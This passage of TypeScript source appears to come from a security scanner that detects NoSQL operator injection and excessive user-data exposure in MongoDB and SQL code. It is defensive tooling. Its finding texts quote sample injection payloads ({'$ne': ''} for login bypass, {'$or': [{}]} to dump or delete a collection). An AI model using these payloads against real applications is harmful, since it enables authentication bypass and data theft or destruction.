                      { standard: 'OWASP', id: 'A03:2021', label: 'Injection' },
                    ],
                    affectedComponents: ['NoSQL Database Query'],
                  });
                }

                // Case 2: Object filter containing direct raw req.body / req.query properties without scalar coercion
                const rawUntrustedProps: string[] = [];
                for (const p of props) {
                  if (p.type !== 'ObjectProperty') continue;
                  const val = p.value as AstNode | undefined;
                  // `{ $eq: x }` compares literally and `$text.$search` accepts only a string.
                  const literalOnly = val?.type === 'ObjectExpression' && ((val.properties as AstNode[]) ?? []).every((q) => (q.key as AstNode | undefined)?.name === '$eq' || getStringValue(q.key as AstNode) === '$eq' || (q.key as AstNode | undefined)?.name === '$search');
                  if (
                    val &&
                    !literalOnly &&
                    hasDirectUntrustedRequestRef(file.content, val) &&
                    !onlyRouteParams(file.content, val) &&
                    !isScalarCoercedExpr(file.content, val) &&
                    !hasScalarTypeGuardInFile(file.content, nodeText(file.content, val))
                  ) {
                    const keyName = String((p.key as AstNode | undefined)?.name || getStringValue(p.key as AstNode) || 'field');
                    rawUntrustedProps.push(keyName);
                  }
                }
                if (rawUntrustedProps.length > 0 && !/mongoSanitize|sanitizeFilter/.test(filterText)) {
                  const isAuthFilter = rawUntrustedProps.some((k) => /pass|pwd|email|user|login|token/i.test(k));
                  addDetection({
                    node,
                    ruleId: 'BE-NOSQL-INJECTION',
                    vulnFamily: 'nosql-injection',
                    sinkKey: `nosql:${memberName}:line:${line}`,
                    title: `NoSQL Operator Injection in \`.${memberName}()\` Filter (${rawUntrustedProps.join(', ')})`,
                    description: `Raw unvalidated request property (${rawUntrustedProps.join(', ')}) passed directly into MongoDB/Mongoose \`.${memberName}()\` query object without scalar type enforcement.`,
                    vulnerabilityCategory: 'NoSQL Injection',
                    cweId: 'CWE-943',
                    owaspCategory: 'A03:2021 Injection',
                    severity: isAuthFilter ? 'Critical' : 'High',
                    confidence: 'High',
                    verificationStatus: 'Strong Evidence',
                    verificationRationale: `AST confirmed direct \`req.body\`/\`req.query\` value inside \`.${memberName}({ ... })\` without string/number scalar coercion or operator sanitization.`,
                    line,
                    perspectives: getRulePerspectives('BE-NOSQL-INJECTION'),
                    userFriendlyExplanation:
                      'Because JSON request bodies can contain objects instead of plain strings, an attacker can send `{"$ne": null}` instead of a password or username to trick MongoDB into matching any account.',
                    technicalExplanation:
                      'Passing unvalidated JSON request properties directly into Mongoose/MongoDB filter objects allows attackers to inject query operators (`$ne`, `$gt`, `$regex`, `$or`) and bypass authentication or access filters.',
                    attackScenario:
                      'An attacker sends `POST /login` with `{"username": "admin", "password": {"$ne": ""}}` to log in as admin without knowing the password.',
                    potentialImpact: 'Authentication bypass, unauthorized record disclosure, and mass data modification.',
                    recommendedRemediation:
                      'Validate request schemas strictly (e.g. Zod `z.string()`), coerce scalar fields explicitly (`String(req.body.username)`), and enable Mongoose `sanitizeFilter`.',
                    remediationExample: {
                      beforeLabel: 'Type-enforced MongoDB query',
                      afterCode: 'if (typeof req.body.username !== "string") return res.status(400).end();\nconst user = await User.findOne({ username: String(req.body.username) });',
                    },
                    verificationMethod: 'Send `{"$ne": ""}` in the JSON request body and verify the API rejects non-string input with HTTP 400.',
                    references: [
                      { standard: 'CWE', id: 'CWE-943', label: 'Improper Neutralization of Special Elements in Data Query Logic' },
                      { standard: 'OWASP', id: 'A03:2021', label: 'Injection' },
                    ],
                    affectedComponents: ['NoSQL Database Query'],
                  });
                }
              } else if (
                hasDirectUntrustedRequestRef(file.content, firstArg) &&
                !onlyRouteParams(file.content, firstArg) &&
                !isScalarCoercedExpr(file.content, firstArg) &&
                !/mongoSanitize|sanitizeFilter/.test(filterText)
              ) {
                // Case 3: Direct untrusted request object passed as entire filter: User.find(req.body) / User.deleteMany(req.query)
                addDetection({
                  node,
                  ruleId: 'BE-NOSQL-INJECTION',
                  vulnFamily: 'nosql-injection',
                  sinkKey: `nosql:${memberName}:line:${line}`,
                  title: `Raw Untrusted Request Object Passed Directly to \`.${memberName}()\``,
                  description: `Untrusted request payload (\`${filterText.slice(0, 60)}\`) is passed directly as the query filter to \`.${memberName}()\`.`,
                  vulnerabilityCategory: 'NoSQL Injection',
                  cweId: 'CWE-943',
                  owaspCategory: 'A03:2021 Injection',
                  severity: 'Critical',
                  confidence: 'High',
                  verificationStatus: 'Strong Evidence',
                  verificationRationale: `AST confirmed untrusted request object passed directly as the filter argument to \`.${memberName}()\`.`,
                  line,
                  perspectives: getRulePerspectives('BE-NOSQL-INJECTION'),
                  userFriendlyExplanation:
                    'Passing `req.body` or `req.query` directly into a database query lets attackers supply arbitrary MongoDB filter operators (`$gt`, `$ne`, `$where`) to read, modify, or delete any document.',
                  technicalExplanation:
                    'Direct passthrough of JSON-parsed request objects into MongoDB query methods grants callers full control over query predicates and operators.',
                  attackScenario:
                    'An attacker sends `{"$or": [{}]}` to `User.find(req.body)` or `User.deleteMany(req.body)` to dump or wipe the entire collection.',
                  potentialImpact: 'Full collection exfiltration, authentication bypass, or mass record deletion.',
                  recommendedRemediation:
                    'Never pass `req.body` or `req.query` directly as a query filter. Construct an explicit allowlisted filter object with strictly validated scalar types.',
                  remediationExample: {
                    beforeLabel: 'Allowlisted scalar query filter',
                    afterCode: 'const filter = { status: String(req.query.status || "active") };\nconst items = await Order.find(filter);',
                  },
                  verificationMethod: 'Submit a query payload containing `{"$ne": null}` and verify it is rejected or ignored.',
                  references: [
                    { standard: 'CWE', id: 'CWE-943', label: 'Improper Neutralization of Special Elements in Data Query Logic' },
                    { standard: 'OWASP', id: 'A03:2021', label: 'Injection' },
                  ],
                  affectedComponents: ['NoSQL Database Query'],
                });
              }
            }
          }
        }

        // 10. Broad SELECT * FROM users OR unprojected User.find() returned directly in API responses
        if (node.type === 'StringLiteral' || node.type === 'TemplateLiteral') {
          const raw = nodeText(file.content, node);
          if (/SELECT\s+\*\s+FROM\s+(?:\w+\s+(?:\w+\s+)?(?:(?:INNER|LEFT|RIGHT|OUTER)\s+)*JOIN\s+)?users\b/i.test(raw) && queryResultIsSent({ ast, code: file.content }, node)) {
            addDetection({
              node,
              ruleId: 'BE-EXCESSIVE-USER-DATA',
              vulnFamily: 'excessive-api-data',
              title: 'Broad SELECT * Query on Users Table Risks Exposing Sensitive Columns',
              description: 'Query fetches all columns (`SELECT * FROM users`) including credential hashes or internal flags.',
              vulnerabilityCategory: 'Excessive Data Exposure',
              cweId: 'CWE-213',
              owaspCategory: 'API3:2023 Broken Object Property Level Authorization',
              severity: 'Medium',
              confidence: 'Medium',
              verificationStatus: 'Needs Review',
              verificationRationale:
                'AST detected `SELECT * FROM users`. Verify that `password_hash` and private fields are stripped before sending HTTP responses.',
              line: nodeLine(node),
              perspectives: [
                { perspective: 'user', categoryCode: 'UT-04', categoryName: 'Privacy & Sensitive Data Exposure' },
                { perspective: 'data', categoryCode: 'DT-03', categoryName: 'Excessive API Data Exposure' },
                { perspective: 'business', categoryCode: 'BT-06', categoryName: 'Customer & Commercial Confidentiality' },
              ],
              userFriendlyExplanation:
                'Selecting every column from the `users` table and sending that object back to the browser often leaks password hashes, reset tokens, or internal admin fields.',
              technicalExplanation:
                'Explicit column projection ensures sensitive database attributes cannot accidentally leak into serialized JSON API payloads.',
              attackScenario:
                'An API client inspects the login response JSON and discovers `user.password_hash` included in the returned object.',
              potentialImpact: 'Exposure of password hashes and internal account metadata.',
              recommendedRemediation:
                'Project only required columns explicitly (e.g., `SELECT id, email, display_name FROM users`) and build a clean DTO before calling `res.json()`.',
              verificationMethod: 'Inspect the API response payload and confirm sensitive columns are absent.',
              references: [{ standard: 'CWE', id: 'CWE-213', label: 'Exposure of Sensitive Information Due to Incompatible Policies' }],
              affectedComponents: ['Database Query / API Response'],
            });
          }
        }

        if (node.type === 'CallExpression') {
          const callee = node.callee as AstNode | undefined;
          const args = (node.arguments as AstNode[] | undefined) || [];
          if (
            callee?.type === 'MemberExpression' &&
            getMemberName(callee) === 'find' &&
            /^(?:User|Users|UserModel)$/.test(nodeText(file.content, callee.object as AstNode)) &&
            (args.length === 0 || (args.length === 1 && nodeText(file.content, args[0]).replace(/\s+/g, '') === '{}'))
          ) {
            const parentText = parent ? nodeText(file.content, parent) : '';
            const hasProjection = /\.select\s*\(|\bprojection\b/.test(parentText);
            const sendsJsonInFile = /\bres\.json\s*\(/.test(file.content);
            if (!hasProjection && sendsJsonInFile) {
              addDetection({
                node,
                ruleId: 'BE-EXCESSIVE-USER-DATA',
                vulnFamily: 'excessive-api-data',
                title: 'Unprojected `User.find()` Query Risks Exposing Sensitive User Fields',
                description: '`User.find()` retrieves complete user documents without field projection (`.select(...)`) in a route returning JSON responses.',
                vulnerabilityCategory: 'Excessive Data Exposure',
                cweId: 'CWE-213',
                owaspCategory: 'API3:2023 Broken Object Property Level Authorization',
                severity: 'Medium',
                confidence: 'Medium',
                verificationStatus: 'Needs Review',
                verificationRationale:
                  'AST detected `User.find()` without explicit projection or `.select()` in a handler sending `res.json()`. Verify password hashes and private attributes are excluded.',
                line: nodeLine(node),
                perspectives: [
                  { perspective: 'user', categoryCode: 'UT-04', categoryName: 'Privacy & Sensitive Data Exposure' },
                  { perspective: 'data', categoryCode: 'DT-03', categoryName: 'Excessive API Data Exposure' },
                  { perspective: 'business', categoryCode: 'BT-06', categoryName: 'Customer & Commercial Confidentiality' },
                ],
                userFriendlyExplanation:
                  'Fetching full user documents without choosing specific safe fields often leaks password hashes, tokens, or private metadata in API responses.',
                technicalExplanation:
                  'Unprojected ORM/ODM `.find()` queries return every schema attribute unless explicitly constrained via `.select("id name")` or projection arguments.',
                attackScenario:
                  'A caller requests `/directory` and receives full user objects containing `passwordHash`, `resetToken`, and internal role flags.',
                potentialImpact: 'Exposure of credential hashes and personal user data.',
                recommendedRemediation:
                  'Explicitly project safe fields (e.g., `User.find({}, "id displayName")` or `.select("id displayName -password")`) before returning JSON.',
                verificationMethod: 'Inspect the JSON response and confirm sensitive fields are absent.',
                references: [{ standard: 'CWE', id: 'CWE-213', label: 'Exposure of Sensitive Information Due to Incompatible Policies' }],
                affectedComponents: ['Database Query / API Response'],
              });
            }
          }
        }
      }
    });

    if (runBackendChecks) {
      for (const hit of findExtendedAstHits(ast, file.content)) {
        if (/^(?:BE-SCRIPT-JSON-INJECTION|SEC-HARDCODED-CREDENTIAL|BE-FIXED-IV)$/.test(hit.ruleId) && isNotShipped(file.path)) continue;
        addDetection({ ...extendedFinding(hit.ruleId, nodeLine(hit.node)), ...hit, line: nodeLine(hit.node) });
      }
    }
  }

  detections.push(...runJsSecurityRules(files.filter((f) => !isThirdPartyBuild(f.content)), { backend: mode !== 'frontend', frontend: mode !== 'backend' }, markup));

  return {
    detections,
    codeQualitySignals,
    frontendFilesAnalyzed,
    backendFilesAnalyzed,
    filesParsedSuccessfully,
    filesParsedUnsuccessfully,
  };
}
